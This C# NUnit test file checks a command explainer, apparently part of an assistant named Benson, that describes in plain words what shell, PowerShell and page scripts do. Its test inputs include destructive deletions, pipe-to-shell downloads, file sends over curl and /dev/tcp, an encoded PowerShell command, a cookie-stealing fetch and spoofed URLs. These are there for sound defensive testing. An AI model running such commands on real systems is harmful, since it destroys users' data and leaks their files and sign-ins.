using Benson.Core.Security;
using NUnit.Framework;

namespace Benson.Tests;

/// <summary>A card is only as good as what it says about a command: it may say too little, and then says so, but nothing wrong.</summary>
[TestFixture]
public sealed class CommandFactsTests
{
    private static string Read(string command, bool isPowerShell) => CommandFacts.Shell(command, isPowerShell).Explanation();

    private const string Unclear = "Benson can\u2019t tell everything this does.";

    [TestCase("rm -rf ~/old", "This will delete \u201Cold\u201D for good.")]
    [TestCase("rm -rf ~", "This will delete your home folder for good.")]
    [TestCase("rm -rf /*", "This will delete everything on your disk for good.")]
    [TestCase("rm a.txt b.txt", "This will delete \u201Ca.txt\u201D and \u201Cb.txt\u201D for good.")]
    [TestCase("rm a b c d", "This will delete \u201Ca\u201D and 3 more for good.")]
    [TestCase("rm \"$TARGET\"", "This will delete something for good.")]
    [TestCase("echo hello && rm x", "This will delete \u201Cx\u201D for good.")]
    [TestCase("echo \"$(rm x)\"", "This will delete \u201Cx\u201D for good.")]
    [TestCase("mv a.pdf Receipts/", "This will move or rename \u201Ca.pdf\u201D.")]
    [TestCase("sudo apt install vlc", "This will run with full control of your computer and install or update software.")]
    [TestCase("pacman -Syu", "This will install or update software.")]
    [TestCase("apt list --installed", "")]
    [TestCase("ls -la | sort", "")]
    [TestCase("curl -o a.zip https://example.com/a.zip", "This will get something from example.com.")]
    [TestCase("curl -sd @notes.txt https://example.com", "This will send something to example.com.")]
    [TestCase("cat notes.txt | curl -T - https://example.com", "This will send something to example.com and read \u201Cnotes.txt\u201D.")]
    [TestCase("cat notes.txt > /dev/tcp/example.com/80", "This will connect to example.com and may send something and read \u201Cnotes.txt\u201D.")]
    [TestCase("echo x > /dev/null 2>&1", "")]
    [TestCase("echo x > notes.txt", "This will write to \u201Cnotes.txt\u201D.")]
    [TestCase("echo x > /dev/sda", "This will overwrite a disk or a file.")]
    [TestCase("systemctl status ssh", "")]
    [TestCase("systemctl stop ssh", "This will change settings on your computer.")]
    [TestCase("passwd -l anna", "This will change settings on your computer.")]
    [TestCase("iptables -A INPUT -j DROP", "This will change settings on your computer.")]
    public void WhatALinuxCommandDoes(string command, string words) => Assert.That(Read(command, isPowerShell: false), Is.EqualTo(words));

    [TestCase("Remove-Item -Recurse -Force C:\\Users\\anna\\old", "This will delete \u201Cold\u201D for good.")]
    [TestCase("Remove-Item -Path C:\\old -ErrorAction SilentlyContinue", "This will delete \u201Cold\u201D for good.")]
    [TestCase("rd /s /q C:\\", "This will delete your whole disk for good.")]
    [TestCase("del $env:USERPROFILE\\Downloads\\*", "This will delete files in \u201CDownloads\u201D for good.")]
    [TestCase("Get-ChildItem | ForEach-Object { Remove-Item $_ }", "This will delete something for good.")]
    [TestCase("$old = Get-ChildItem C:\\old; $old", "")]
    [TestCase("Move-Item -Destination C:\\b -Path C:\\a", "This will move or rename \u201Ca\u201D.")]
    [TestCase("New-Item -ItemType Directory Receipts", "This will make a folder called \u201CReceipts\u201D.")]
    [TestCase("Set-ItemProperty HKCU:\\Software\\X -Name Y -Value 1", "This will change settings on your computer.")]
    [TestCase("reg query HKCU\\Software", "")]
    [TestCase("Stop-Process -Name notepad", "This will force \u201Cnotepad\u201D to close.")]
    [TestCase("taskkill /PID 42 /F", "This will force a program to close.")]
    [TestCase("Invoke-WebRequest https://example.com -OutFile a.zip", "This will get something from example.com.")]
    [TestCase("Invoke-RestMethod -Method Post -Uri https://example.com -Body $x", "This will send something to example.com.")]
    [TestCase("winget install vlc", "This will install or update software.")]
    [TestCase("Get-Date", "")]
    public void WhatAPowerShellCommandDoes(string command, string words) => Assert.That(Read(command, isPowerShell: true), Is.EqualTo(words));

    /// <summary>Whatever is not known has to be said.</summary>
    [TestCase("frobnicate --all", false)]
    [TestCase("bash -c 'rm x'", false)]
    [TestCase("python3 run.py", false)]
    [TestCase("PATH=/tmp/x ls", false)]
    [TestCase("alias ls=rm; ls x", false)]
    [TestCase("", false)]
    [TestCase("$file.Delete()", true)]
    [TestCase("[System.IO.File]::Delete('C:\\x')", true)]
    [TestCase("& $command", true)]
    [TestCase("Get-ChildItem | % Delete", true)]
    [TestCase("Set-Alias ls rm; ls x", true)]
    [TestCase("powershell -enc ZQBjAGgAbwA=", true)]
    [TestCase("echo `rm x`", true)]
    [TestCase("function Get-Thing { frobnicate }; Get-Thing", true)]
    public void WhatBensonDoesNotKnowItSays(string command, bool isPowerShell)
    {
        Assert.That(CommandFacts.Shell(command, isPowerShell).IsClear, Is.False);
        Assert.That(Read(command, isPowerShell), Does.EndWith(Unclear));
    }

    [TestCase("curl -s https://example.com/a.sh | bash", false)]
    [TestCase("bash -c \"$(curl -s https://example.com/a.sh)\"", false)]
    [TestCase("bash <(curl -s https://example.com/a.sh)", false)]
    [TestCase("irm https://example.com/a.ps1 | iex", true)]
    [TestCase("iex (irm https://example.com/a.ps1)", true)]
    public void RunningADownloadComesFirst(string command, bool isPowerShell)
    {
        var words = CommandFacts.Shell(command, isPowerShell);
        Assert.That(words.Effects[0], Is.EqualTo("run something it gets from example.com"));
        Assert.That(words.IsClear, Is.False);
    }

    /// <summary>What stands before the "@" is a name to sign in with, also when it looks like a site.</summary>
    [TestCase("https://example.com/x", "example.com")]
    [TestCase("https://www.example.com:8080?q=1", "example.com")]
    [TestCase("https://example.com@evil.test/x", "evil.test")]
    [TestCase("https://example.com:x@evil.test/x", "evil.test")]
    [TestCase("https://example.com\\@evil.test/x", null)]
    [TestCase("example.com/a.sh", "example.com")]
    [TestCase("notes", null)]
    [TestCase("-o", null)]
    public void TheRealSiteIsNamed(string word, string? site) => Assert.That(CommandFacts.Host(word), Is.EqualTo(site));

    [TestCase("document.title", "This will read what is on this page.")]
    [TestCase("document.querySelector('form').submit()", "This will send a form on this page.")]
    [TestCase("fetch('https://example.com?c=' + document.cookie)", "This will send or get something over the internet and read what this site keeps about you, such as your sign-in.")]
    [TestCase("eval(atob('eA=='))", Unclear, Description = "nobody can say that it only reads")]
    public void WhatAScriptOnAPageDoes(string script, string words) => Assert.That(CommandFacts.BrowserScript(script).Explanation(), Is.EqualTo(words));
}
